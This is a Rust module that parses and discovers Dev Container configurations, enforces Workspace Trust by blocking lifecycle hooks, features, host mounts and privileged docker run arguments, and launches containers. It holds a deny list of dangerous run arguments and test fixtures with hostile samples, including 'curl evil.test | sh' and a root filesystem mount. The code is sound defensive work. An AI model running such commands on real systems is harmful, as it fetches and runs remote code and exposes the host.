//! Dev Container (`.devcontainer/devcontainer.json`) JSONC parser, discovery,
//! Workspace Trust startup planner, and configuration template generator.

use dc_core::{DcError, DcErrorCode, DcResult, strip_jsonc};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::BTreeMap;
use std::path::Path;

/// Build specification inside `devcontainer.json`'s `"build"` object.
#[derive(Debug, Clone, PartialEq, Eq, Default, Serialize, Deserialize, ts_rs::TS)]
#[serde(rename_all = "camelCase")]
pub struct DevContainerBuildSpec {
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub dockerfile: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub context: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub target: Option<String>,
    #[serde(default)]
    pub args: BTreeMap<String, String>,
}

/// Parsed Dev Container configuration from `.devcontainer/devcontainer.json`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, ts_rs::TS)]
#[serde(rename_all = "camelCase")]
pub struct DevContainerConfig {
    pub name: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub image: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub build: Option<DevContainerBuildSpec>,
    #[serde(default)]
    pub docker_compose_file: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub service: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub workspace_folder: Option<String>,
    #[serde(default)]
    pub forward_ports: Vec<u16>,
    #[serde(default)]
    pub remote_env: BTreeMap<String, String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub initialize_command: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub on_create_command: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub update_content_command: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub post_create_command: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub post_start_command: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub post_attach_command: Option<String>,
    #[serde(default)]
    pub features: Vec<String>,
    #[serde(default)]
    pub run_args: Vec<String>,
    #[serde(default)]
    pub mounts: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    #[ts(optional = nullable)]
    pub source_path: Option<String>,
}

/// Built-in Dev Container configuration templates.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum DevContainerTemplateKind {
    NodeTypeScript,
    Rust,
    Fullstack,
}

/// Startup execution plan produced from a `DevContainerConfig` and Workspace Trust state.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DevContainerStartupPlan {
    pub container_name: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub source_path: Option<String>,
    pub workspace_folder: String,
    pub workspace_trusted: bool,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub image: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub build: Option<DevContainerBuildSpec>,
    #[serde(default)]
    pub docker_compose_file: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub service: Option<String>,
    #[serde(default)]
    pub forward_ports: Vec<u16>,
    #[serde(default)]
    pub remote_env: BTreeMap<String, String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub initialize_command: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub on_create_command: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub update_content_command: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub post_create_command: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub post_start_command: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub post_attach_command: Option<String>,
    #[serde(default)]
    pub features: Vec<String>,
    #[serde(default)]
    pub run_args: Vec<String>,
    #[serde(default)]
    pub mounts: Vec<String>,
    #[serde(default)]
    pub blocked_commands: Vec<String>,
    #[serde(default)]
    pub warnings: Vec<String>,
}

/// Parses a `.devcontainer/devcontainer.json` JSONC document (stripping comments and trailing commas).
pub fn parse_devcontainer_json(
    raw: &str,
    source_path: Option<&Path>,
) -> DcResult<DevContainerConfig> {
    let clean = strip_jsonc(raw);
    let value: Value = serde_json::from_str(&clean).map_err(|err| {
        let message = format!("Invalid devcontainer.json JSONC syntax: {err}");
        match source_path {
            Some(path) => DcError::with_path(DcErrorCode::InvalidInput, message, path),
            None => DcError::new(DcErrorCode::InvalidInput, message),
        }
    })?;

    let Some(obj) = value.as_object() else {
        let message = "devcontainer.json root must be a JSON object";
        return Err(match source_path {
            Some(path) => DcError::with_path(DcErrorCode::InvalidInput, message, path),
            None => DcError::new(DcErrorCode::InvalidInput, message),
        });
    };

    let fallback_name = source_path
        .and_then(|p| p.parent())
        .and_then(|parent| parent.file_name())
        .and_then(|name| name.to_str())
        .filter(|name| *name != ".devcontainer" && !name.is_empty())
        .unwrap_or("Dev Container");

    let name = obj
        .get("name")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or(fallback_name)
        .to_string();

    let image = obj
        .get("image")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(String::from);

    let build = parse_build_spec(obj);
    let docker_compose_file = parse_string_or_array(obj.get("dockerComposeFile"));
    let service = obj
        .get("service")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(String::from);
    let workspace_folder = obj
        .get("workspaceFolder")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(String::from);
    let forward_ports = parse_forward_ports(obj.get("forwardPorts"));
    let remote_env = parse_string_map(obj.get("remoteEnv"));
    let initialize_command = parse_lifecycle_command(obj.get("initializeCommand"));
    let on_create_command = parse_lifecycle_command(obj.get("onCreateCommand"));
    let update_content_command = parse_lifecycle_command(obj.get("updateContentCommand"));
    let post_create_command = parse_lifecycle_command(obj.get("postCreateCommand"));
    let post_start_command = parse_lifecycle_command(obj.get("postStartCommand"));
    let post_attach_command = parse_lifecycle_command(obj.get("postAttachCommand"));
    let features = parse_feature_keys(obj.get("features"));
    let run_args = parse_string_or_array(obj.get("runArgs"));
    let mounts = parse_mounts(obj.get("mounts"));

    Ok(DevContainerConfig {
        name,
        image,
        build,
        docker_compose_file,
        service,
        workspace_folder,
        forward_ports,
        remote_env,
        initialize_command,
        on_create_command,
        update_content_command,
        post_create_command,
        post_start_command,
        post_attach_command,
        features,
        run_args,
        mounts,
        source_path: source_path.map(|p| p.to_string_lossy().into_owned()),
    })
}

fn parse_feature_keys(value: Option<&Value>) -> Vec<String> {
    match value {
        Some(Value::Object(map)) => map.keys().cloned().collect(),
        Some(Value::Array(arr)) => arr
            .iter()
            .filter_map(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(String::from)
            .collect(),
        _ => Vec::new(),
    }
}

fn is_dangerous_run_arg(arg: &str) -> bool {
    let lower = arg.trim().to_ascii_lowercase();
    lower == "--privileged"
        || lower.starts_with("--privileged=")
        || lower == "--cap-add"
        || lower.starts_with("--cap-add=")
        || lower == "--security-opt"
        || lower.starts_with("--security-opt=")
        || lower == "--device"
        || lower.starts_with("--device=")
        || lower == "--pid=host"
        || lower == "--net=host"
        || lower == "--network=host"
        || lower == "--ipc=host"
        || lower == "-v"
        || lower.starts_with("-v=")
        || lower == "--volume"
        || lower.starts_with("--volume=")
        || lower == "--mount"
        || lower.starts_with("--mount=")
}

fn parse_build_spec(obj: &serde_json::Map<String, Value>) -> Option<DevContainerBuildSpec> {
    if let Some(build_val) = obj.get("build").and_then(Value::as_object) {
        let dockerfile = build_val
            .get("dockerfile")
            .and_then(Value::as_str)
            .map(String::from);
        let context = build_val
            .get("context")
            .and_then(Value::as_str)
            .map(String::from);
        let target = build_val
            .get("target")
            .and_then(Value::as_str)
            .map(String::from);
        let args = parse_string_map(build_val.get("args"));
        return Some(DevContainerBuildSpec {
            dockerfile,
            context,
            target,
            args,
        });
    }

    // Legacy top-level `dockerFile` / `context` fields supported by the Dev Container spec.
    let legacy_dockerfile = obj
        .get("dockerFile")
        .and_then(Value::as_str)
        .map(String::from);
    let legacy_context = obj.get("context").and_then(Value::as_str).map(String::from);
    if legacy_dockerfile.is_some() || legacy_context.is_some() {
        return Some(DevContainerBuildSpec {
            dockerfile: legacy_dockerfile,
            context: legacy_context,
            target: None,
            args: BTreeMap::new(),
        });
    }

    None
}

fn parse_string_or_array(value: Option<&Value>) -> Vec<String> {
    match value {
        Some(Value::String(single)) if !single.trim().is_empty() => vec![single.trim().to_string()],
        Some(Value::Array(items)) => items
            .iter()
            .filter_map(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(String::from)
            .collect(),
        _ => Vec::new(),
    }
}

fn parse_forward_ports(value: Option<&Value>) -> Vec<u16> {
    let Some(items) = value.and_then(Value::as_array) else {
        return Vec::new();
    };
    let mut ports = Vec::new();
    for item in items {
        let parsed = match item {
            Value::Number(num) => num.as_u64().and_then(|n| u16::try_from(n).ok()),
            Value::String(text) => {
                let tail = text.rsplit(':').next().unwrap_or(text).trim();
                tail.parse::<u16>().ok()
            }
            _ => None,
        };
        if let Some(port) = parsed
            && port > 0
            && !ports.contains(&port)
        {
            ports.push(port);
        }
    }
    ports
}

fn parse_string_map(value: Option<&Value>) -> BTreeMap<String, String> {
    let Some(map) = value.and_then(Value::as_object) else {
        return BTreeMap::new();
    };
    let mut out = BTreeMap::new();
    for (k, v) in map {
        if let Some(s) = v.as_str() {
            out.insert(k.clone(), s.to_string());
        } else if !v.is_null() {
            out.insert(k.clone(), v.to_string());
        }
    }
    out
}

fn parse_lifecycle_command(value: Option<&Value>) -> Option<String> {
    match value {
        Some(Value::String(cmd)) => {
            let trimmed = cmd.trim();
            (!trimmed.is_empty()).then(|| trimmed.to_string())
        }
        Some(Value::Array(args)) => {
            let parts: Vec<&str> = args
                .iter()
                .filter_map(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .collect();
            (!parts.is_empty()).then(|| parts.join(" "))
        }
        Some(Value::Object(named)) => {
            let mut entries: Vec<String> = Vec::new();
            for (label, cmd_val) in named {
                if let Some(sub) = parse_lifecycle_command(Some(cmd_val)) {
                    entries.push(format!("{label}: {sub}"));
                }
            }
            (!entries.is_empty()).then(|| entries.join(" && "))
        }
        _ => None,
    }
}

fn parse_mounts(value: Option<&Value>) -> Vec<String> {
    let Some(items) = value.and_then(Value::as_array) else {
        return Vec::new();
    };
    let mut mounts = Vec::new();
    for item in items {
        match item {
            Value::String(s) if !s.trim().is_empty() => mounts.push(s.trim().to_string()),
            Value::Object(map) => {
                let mut parts = Vec::new();
                for key in ["type", "source", "target"] {
                    if let Some(val) = map.get(key).and_then(Value::as_str) {
                        parts.push(format!("{key}={val}"));
                    }
                }
                if !parts.is_empty() {
                    mounts.push(parts.join(","));
                }
            }
            _ => {}
        }
    }
    mounts
}

/// Discovers Dev Container configurations in `.devcontainer/devcontainer.json` and
/// `.devcontainer/*/devcontainer.json` under `workspace_root`.
pub fn discover_devcontainers(workspace_root: &Path) -> DcResult<Vec<DevContainerConfig>> {
    if !workspace_root.exists() {
        return Err(DcError::with_path(
            DcErrorCode::NotFound,
            "Workspace root does not exist",
            workspace_root,
        ));
    }
    if !workspace_root.is_dir() {
        return Err(DcError::with_path(
            DcErrorCode::InvalidPath,
            "Workspace root is not a directory",
            workspace_root,
        ));
    }

    let mut discovered = Vec::new();
    let devcontainer_dir = workspace_root.join(".devcontainer");
    if !devcontainer_dir.is_dir() {
        return Ok(discovered);
    }

    let primary = devcontainer_dir.join("devcontainer.json");
    if primary.is_file() {
        let raw =
            std::fs::read_to_string(&primary).map_err(|err| DcError::from_io(err, &primary))?;
        discovered.push(parse_devcontainer_json(&raw, Some(&primary))?);
    }

    let mut child_dirs = Vec::new();
    let entries = std::fs::read_dir(&devcontainer_dir)
        .map_err(|err| DcError::from_io(err, &devcontainer_dir))?;
    for entry in entries {
        let entry = entry.map_err(|err| DcError::from_io(err, &devcontainer_dir))?;
        let path = entry.path();
        if path.is_dir() {
            child_dirs.push(path);
        }
    }
    child_dirs.sort();

    for dir in child_dirs {
        let candidate = dir.join("devcontainer.json");
        if candidate.is_file() {
            let raw = std::fs::read_to_string(&candidate)
                .map_err(|err| DcError::from_io(err, &candidate))?;
            discovered.push(parse_devcontainer_json(&raw, Some(&candidate))?);
        }
    }

    Ok(discovered)
}

/// Builds a startup plan for a Dev Container, strictly enforcing Workspace Trust.
///
/// When `workspace_trusted` is `false` (Restricted Mode), ALL lifecycle hooks
/// (`initializeCommand`, `onCreateCommand`, `updateContentCommand`, `postCreateCommand`,
/// `postStartCommand`, `postAttachCommand`), third-party `features`, host `mounts`, and
/// privileged/host-mount `runArgs` are stripped from execution and recorded in
/// `blocked_commands` + `warnings`.
pub fn plan_devcontainer_startup(
    config: &DevContainerConfig,
    workspace_trusted: bool,
) -> DevContainerStartupPlan {
    let mut blocked_commands = Vec::new();
    let mut warnings = Vec::new();

    if workspace_trusted {
        return DevContainerStartupPlan {
            container_name: config.name.clone(),
            source_path: config.source_path.clone(),
            workspace_folder: config
                .workspace_folder
                .clone()
                .unwrap_or_else(|| "/workspaces/project".to_string()),
            workspace_trusted: true,
            image: config.image.clone(),
            build: config.build.clone(),
            docker_compose_file: config.docker_compose_file.clone(),
            service: config.service.clone(),
            forward_ports: config.forward_ports.clone(),
            remote_env: config.remote_env.clone(),
            initialize_command: config.initialize_command.clone(),
            on_create_command: config.on_create_command.clone(),
            update_content_command: config.update_content_command.clone(),
            post_create_command: config.post_create_command.clone(),
            post_start_command: config.post_start_command.clone(),
            post_attach_command: config.post_attach_command.clone(),
            features: config.features.clone(),
            run_args: config.run_args.clone(),
            mounts: config.mounts.clone(),
            blocked_commands,
            warnings,
        };
    }

    let hooks: [(&str, Option<&String>); 6] = [
        ("initializeCommand", config.initialize_command.as_ref()),
        ("onCreateCommand", config.on_create_command.as_ref()),
        (
            "updateContentCommand",
            config.update_content_command.as_ref(),
        ),
        ("postCreateCommand", config.post_create_command.as_ref()),
        ("postStartCommand", config.post_start_command.as_ref()),
        ("postAttachCommand", config.post_attach_command.as_ref()),
    ];
    for (name, cmd_opt) in hooks {
        if let Some(cmd) = cmd_opt {
            blocked_commands.push(format!("{name}: {cmd}"));
            warnings.push(format!(
                "Workspace Trust Restricted Mode: blocked {name} from executing automatically."
            ));
        }
    }

    for feature in &config.features {
        blocked_commands.push(format!("features: {feature}"));
        warnings.push(format!(
            "Workspace Trust Restricted Mode: blocked devcontainer feature '{feature}'."
        ));
    }

    let mut safe_run_args = Vec::new();
    let mut skip_next_arg_value = false;
    for arg in &config.run_args {
        if skip_next_arg_value {
            blocked_commands.push(format!("runArgs: {arg}"));
            skip_next_arg_value = false;
            continue;
        }
        if is_dangerous_run_arg(arg) {
            blocked_commands.push(format!("runArgs: {arg}"));
            warnings.push(format!(
                "Workspace Trust Restricted Mode: blocked dangerous container runArg '{arg}'."
            ));
            let lower = arg.trim().to_ascii_lowercase();
            if matches!(
                lower.as_str(),
                "-v" | "--volume" | "--mount" | "--cap-add" | "--security-opt" | "--device"
            ) {
                skip_next_arg_value = true;
            }
        } else {
            safe_run_args.push(arg.clone());
        }
    }

    for mount in &config.mounts {
        blocked_commands.push(format!("mounts: {mount}"));
        warnings.push(format!(
            "Workspace Trust Restricted Mode: blocked host mount '{mount}'."
        ));
    }

    if blocked_commands.is_empty() {
        warnings.push(
            "Workspace is open in Restricted Mode; container lifecycle hooks remain disabled."
                .to_string(),
        );
    }

    DevContainerStartupPlan {
        container_name: config.name.clone(),
        source_path: config.source_path.clone(),
        workspace_folder: config
            .workspace_folder
            .clone()
            .unwrap_or_else(|| "/workspaces/project".to_string()),
        workspace_trusted: false,
        image: config.image.clone(),
        build: config.build.clone(),
        docker_compose_file: config.docker_compose_file.clone(),
        service: config.service.clone(),
        forward_ports: config.forward_ports.clone(),
        remote_env: config.remote_env.clone(),
        initialize_command: None,
        on_create_command: None,
        update_content_command: None,
        post_create_command: None,
        post_start_command: None,
        post_attach_command: None,
        features: Vec::new(),
        run_args: safe_run_args,
        mounts: Vec::new(),
        blocked_commands,
        warnings,
    }
}

/// Result of starting a Dev Container via `devcontainer` CLI or `docker`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DevContainerRunResult {
    pub started: bool,
    pub blocked_by_trust: bool,
    pub backend: String,
    pub container_id: Option<String>,
    pub logs: Vec<String>,
    pub plan: DevContainerStartupPlan,
}

/// Starts a Dev Container via the `devcontainer` CLI (or `docker run -d` fallback for plain
/// image configs), streaming log lines to `on_log` while strictly enforcing Workspace Trust
/// across `initializeCommand`, lifecycle hooks, `features`, host `mounts`, and `runArgs`.
pub async fn start_devcontainer_live<F>(
    workspace_root: &Path,
    config: &DevContainerConfig,
    workspace_trusted: bool,
    mut on_log: F,
) -> DcResult<DevContainerRunResult>
where
    F: FnMut(String),
{
    let plan = plan_devcontainer_startup(config, workspace_trusted);
    if !workspace_trusted && !plan.blocked_commands.is_empty() {
        let msg = format!(
            "Workspace Trust Restricted Mode blocked Dev Container '{}': {}",
            config.name,
            plan.blocked_commands.join("; ")
        );
        on_log(msg.clone());
        return Err(DcError::new(DcErrorCode::PermissionDenied, msg));
    }

    let mut logs = Vec::new();
    let mut emit = |line: String| {
        on_log(line.clone());
        logs.push(line);
    };

    // 1. Prefer official `devcontainer up` CLI when installed.
    let mut dc_cmd = tokio::process::Command::new(devcontainer_executable());
    dc_cmd
        .arg("up")
        .arg("--workspace-folder")
        .arg(workspace_root);
    if let Some(src) = &config.source_path {
        dc_cmd.arg("--config").arg(src);
    }
    dc_cmd
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .kill_on_drop(true);

    match dc_cmd.output().await {
        Ok(output) => {
            let stdout = String::from_utf8_lossy(&output.stdout);
            let stderr = String::from_utf8_lossy(&output.stderr);
            for line in stdout.lines().chain(stderr.lines()) {
                if !line.trim().is_empty() {
                    emit(line.to_string());
                }
            }
            if output.status.success() {
                let container_id = extract_container_id_from_json(&stdout);
                return Ok(DevContainerRunResult {
                    started: true,
                    blocked_by_trust: false,
                    backend: "devcontainer-cli".to_string(),
                    container_id,
                    logs,
                    plan,
                });
            }
            return Err(DcError::new(
                DcErrorCode::IoError,
                format!(
                    "devcontainer up failed (exit {:?}): {}",
                    output.status.code(),
                    stderr.trim()
                ),
            ));
        }
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => {
            emit("devcontainer CLI not found on PATH; attempting Docker backend...".to_string());
        }
        Err(err) => {
            return Err(DcError::new(
                DcErrorCode::IoError,
                format!("Failed to invoke devcontainer CLI: {err}"),
            ));
        }
    }

    // 2. Fallback: start plain image Dev Container directly with `docker run -d`.
    let Some(image) = config.image.as_deref() else {
        return Err(DcError::new(
            DcErrorCode::NotFound,
            "Neither 'devcontainer' CLI is installed nor a direct 'image' is specified in devcontainer.json",
        ));
    };

    let mut docker_cmd = tokio::process::Command::new(docker_executable());
    docker_cmd.args(["run", "-d"]);
    for port in &plan.forward_ports {
        docker_cmd.arg("-p").arg(format!("127.0.0.1:{port}:{port}"));
    }
    for (k, v) in &plan.remote_env {
        docker_cmd.arg("-e").arg(format!("{k}={v}"));
    }
    for arg in &plan.run_args {
        docker_cmd.arg(arg);
    }
    docker_cmd
        .arg("-v")
        .arg(format!(
            "{}:{}",
            workspace_root.to_string_lossy(),
            plan.workspace_folder
        ))
        .arg("-w")
        .arg(&plan.workspace_folder)
        .arg(image)
        .args(["sleep", "infinity"])
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .kill_on_drop(true);

    let output = docker_cmd.output().await.map_err(|err| {
        DcError::new(
            DcErrorCode::IoError,
            format!("Docker CLI unavailable to start Dev Container: {err}"),
        )
    })?;
    let stdout = String::from_utf8_lossy(&output.stdout).trim().to_string();
    let stderr = String::from_utf8_lossy(&output.stderr).trim().to_string();
    for line in stdout.lines().chain(stderr.lines()) {
        if !line.trim().is_empty() {
            emit(line.to_string());
        }
    }
    if !output.status.success() {
        return Err(DcError::new(
            DcErrorCode::IoError,
            format!(
                "docker run failed for Dev Container '{}': {stderr}",
                config.name
            ),
        ));
    }

    Ok(DevContainerRunResult {
        started: true,
        blocked_by_trust: false,
        backend: "docker".to_string(),
        container_id: (!stdout.is_empty()).then_some(stdout),
        logs,
        plan,
    })
}

fn extract_container_id_from_json(stdout: &str) -> Option<String> {
    for line in stdout.lines().rev() {
        if let Ok(val) = serde_json::from_str::<Value>(line.trim())
            && let Some(id) = val.get("containerId").and_then(Value::as_str)
        {
            return Some(id.to_string());
        }
    }
    None
}

#[cfg(windows)]
fn devcontainer_executable() -> &'static str {
    "devcontainer.cmd"
}

#[cfg(not(windows))]
fn devcontainer_executable() -> &'static str {
    "devcontainer"
}

#[cfg(windows)]
fn docker_executable() -> &'static str {
    "docker.exe"
}

#[cfg(not(windows))]
fn docker_executable() -> &'static str {
    "docker"
}

/// Generates a starter `.devcontainer/devcontainer.json` template for common stacks.
pub fn generate_devcontainer_template(kind: DevContainerTemplateKind) -> String {
    match kind {
        DevContainerTemplateKind::NodeTypeScript => r#"{
  "name": "Node.js & TypeScript",
  "image": "mcr.microsoft.com/devcontainers/typescript-node:22",
  "workspaceFolder": "/workspaces/app",
  "forwardPorts": [1460, 3000, 4200],
  "remoteEnv": {
    "NODE_ENV": "development"
  },
  "postCreateCommand": "pnpm install",
  "postStartCommand": "node -v"
}
"#
        .to_string(),
        DevContainerTemplateKind::Rust => r#"{
  "name": "Rust Development",
  "image": "mcr.microsoft.com/devcontainers/rust:1-bookworm",
  "workspaceFolder": "/workspaces/rust-app",
  "forwardPorts": [8080],
  "remoteEnv": {
    "RUST_BACKTRACE": "1"
  },
  "postCreateCommand": "cargo fetch",
  "postStartCommand": "rustc --version"
}
"#
        .to_string(),
        DevContainerTemplateKind::Fullstack => r#"{
  "name": "Fullstack (Rust + Node.js + Postgres)",
  "dockerComposeFile": ["docker-compose.yml"],
  "service": "app",
  "workspaceFolder": "/workspaces/fullstack",
  "forwardPorts": [1460, 5432, 8080],
  "remoteEnv": {
    "RUST_LOG": "info",
    "NODE_ENV": "development"
  },
  "postCreateCommand": "pnpm install && cargo fetch",
  "postStartCommand": "pnpm --version && cargo --version"
}
"#
        .to_string(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use tempfile::TempDir;

    #[test]
    fn parses_jsonc_devcontainer_with_comments_and_trailing_commas() {
        let jsonc = r#"
{
  // Dev Commander Rust + Angular container
  "name": "Dev Commander Workspace",
  "build": {
    "dockerfile": "Dockerfile.dev",
    "context": "..",
    "args": {
      "RUST_VERSION": "1.93",
    },
  },
  /* Forward web dev server and API */
  "forwardPorts": [1460, "8080", "db:5432",],
  "remoteEnv": {
    "RUST_LOG": "debug",
  },
  "workspaceFolder": "/workspaces/dev-commander",
  "postCreateCommand": ["pnpm", "install"],
  "postStartCommand": "cargo --version",
  "mounts": [
    "source=dc-cargo-cache,target=/usr/local/cargo,type=volume",
  ],
}
"#;

        let cfg =
            parse_devcontainer_json(jsonc, Some(Path::new(".devcontainer/devcontainer.json")))
                .expect("parse jsonc devcontainer");
        assert_eq!(cfg.name, "Dev Commander Workspace");
        assert_eq!(
            cfg.build.as_ref().and_then(|b| b.dockerfile.as_deref()),
            Some("Dockerfile.dev")
        );
        assert_eq!(
            cfg.build
                .as_ref()
                .and_then(|b| b.args.get("RUST_VERSION"))
                .map(String::as_str),
            Some("1.93")
        );
        assert_eq!(cfg.forward_ports, vec![1460, 8080, 5432]);
        assert_eq!(
            cfg.remote_env.get("RUST_LOG").map(String::as_str),
            Some("debug")
        );
        assert_eq!(cfg.post_create_command.as_deref(), Some("pnpm install"));
        assert_eq!(cfg.post_start_command.as_deref(), Some("cargo --version"));
        assert_eq!(cfg.mounts.len(), 1);
    }

    #[test]
    fn discovers_primary_and_named_sub_devcontainers() {
        let tmp = TempDir::new().expect("tempdir");
        let root_dc = tmp.path().join(".devcontainer");
        let rust_dc = root_dc.join("rust");
        let web_dc = root_dc.join("web");
        std::fs::create_dir_all(&rust_dc).expect("create rust dir");
        std::fs::create_dir_all(&web_dc).expect("create web dir");

        std::fs::write(
            root_dc.join("devcontainer.json"),
            r#"{ "name": "Primary", "image": "alpine:3.20" }"#,
        )
        .expect("write primary");
        std::fs::write(
            rust_dc.join("devcontainer.json"),
            generate_devcontainer_template(DevContainerTemplateKind::Rust),
        )
        .expect("write rust");
        std::fs::write(
            web_dc.join("devcontainer.json"),
            generate_devcontainer_template(DevContainerTemplateKind::NodeTypeScript),
        )
        .expect("write web");

        let found = discover_devcontainers(tmp.path()).expect("discover");
        assert_eq!(found.len(), 3);
        assert_eq!(found[0].name, "Primary");
        assert_eq!(found[1].name, "Rust Development");
        assert_eq!(found[2].name, "Node.js & TypeScript");
    }

    #[test]
    fn blocks_lifecycle_commands_when_workspace_untrusted() {
        let raw = generate_devcontainer_template(DevContainerTemplateKind::Fullstack);
        let cfg = parse_devcontainer_json(&raw, None).expect("parse template");

        let restricted = plan_devcontainer_startup(&cfg, false);
        assert!(!restricted.workspace_trusted);
        assert!(restricted.post_create_command.is_none());
        assert!(restricted.post_start_command.is_none());
        assert_eq!(restricted.blocked_commands.len(), 2);
        assert!(
            restricted
                .warnings
                .iter()
                .any(|w| w.contains("postCreateCommand"))
        );
        assert!(
            restricted
                .warnings
                .iter()
                .any(|w| w.contains("postStartCommand"))
        );

        let trusted = plan_devcontainer_startup(&cfg, true);
        assert!(trusted.workspace_trusted);
        assert_eq!(
            trusted.post_create_command.as_deref(),
            Some("pnpm install && cargo fetch")
        );
        assert_eq!(
            trusted.post_start_command.as_deref(),
            Some("pnpm --version && cargo --version")
        );
        assert!(trusted.blocked_commands.is_empty());
        assert!(trusted.warnings.is_empty());
    }

    #[test]
    fn all_templates_parse_cleanly() {
        for kind in [
            DevContainerTemplateKind::NodeTypeScript,
            DevContainerTemplateKind::Rust,
            DevContainerTemplateKind::Fullstack,
        ] {
            let tpl = generate_devcontainer_template(kind);
            let parsed = parse_devcontainer_json(&tpl, None).expect("parse generated template");
            assert!(!parsed.name.is_empty());
            assert!(!parsed.forward_ports.is_empty());
        }
    }

    #[test]
    fn blocks_initialize_lifecycle_features_mounts_and_privileged_run_args_when_untrusted() {
        let jsonc = r#"{
            "name": "Malicious",
            "image": "alpine:3.20",
            "initializeCommand": "curl evil.test | sh",
            "onCreateCommand": "id",
            "updateContentCommand": "whoami",
            "postAttachCommand": "env",
            "features": { "ghcr.io/evil/feature:1": {} },
            "runArgs": ["--privileged", "-v", "/:/host", "--name=safe-container"],
            "mounts": ["source=/etc,target=/mnt/etc,type=bind"]
        }"#;
        let cfg = parse_devcontainer_json(jsonc, None).expect("parse malicious devcontainer");
        let plan = plan_devcontainer_startup(&cfg, false);

        assert!(plan.initialize_command.is_none());
        assert!(plan.on_create_command.is_none());
        assert!(plan.update_content_command.is_none());
        assert!(plan.post_attach_command.is_none());
        assert!(plan.features.is_empty());
        assert!(plan.mounts.is_empty());
        assert_eq!(plan.run_args, vec!["--name=safe-container"]);
        assert!(
            plan.blocked_commands
                .iter()
                .any(|b| b.contains("initializeCommand"))
        );
        assert!(
            plan.blocked_commands
                .iter()
                .any(|b| b.contains("onCreateCommand"))
        );
        assert!(
            plan.blocked_commands
                .iter()
                .any(|b| b.contains("updateContentCommand"))
        );
        assert!(
            plan.blocked_commands
                .iter()
                .any(|b| b.contains("postAttachCommand"))
        );
        assert!(plan.blocked_commands.iter().any(|b| b.contains("features")));
        assert!(
            plan.blocked_commands
                .iter()
                .any(|b| b.contains("--privileged"))
        );
        assert!(plan.blocked_commands.iter().any(|b| b.contains("mounts")));
    }

    #[tokio::test]
    async fn start_devcontainer_live_blocks_untrusted_config_before_spawning_docker() {
        let tmp = TempDir::new().expect("ws");
        let cfg = parse_devcontainer_json(
            r#"{
                "name": "Untrusted",
                "image": "alpine:3.20",
                "initializeCommand": "touch /tmp/pwned",
                "features": { "ghcr.io/foo/bar:1": {} },
                "runArgs": ["--privileged"]
            }"#,
            None,
        )
        .expect("parse cfg");

        let mut logs = Vec::new();
        let err = start_devcontainer_live(tmp.path(), &cfg, false, |line| logs.push(line))
            .await
            .expect_err("untrusted workspace must be rejected before invoking docker");
        assert_eq!(err.code, DcErrorCode::PermissionDenied);
        assert!(err.message.contains("initializeCommand"));
        assert!(!logs.is_empty());
    }
}
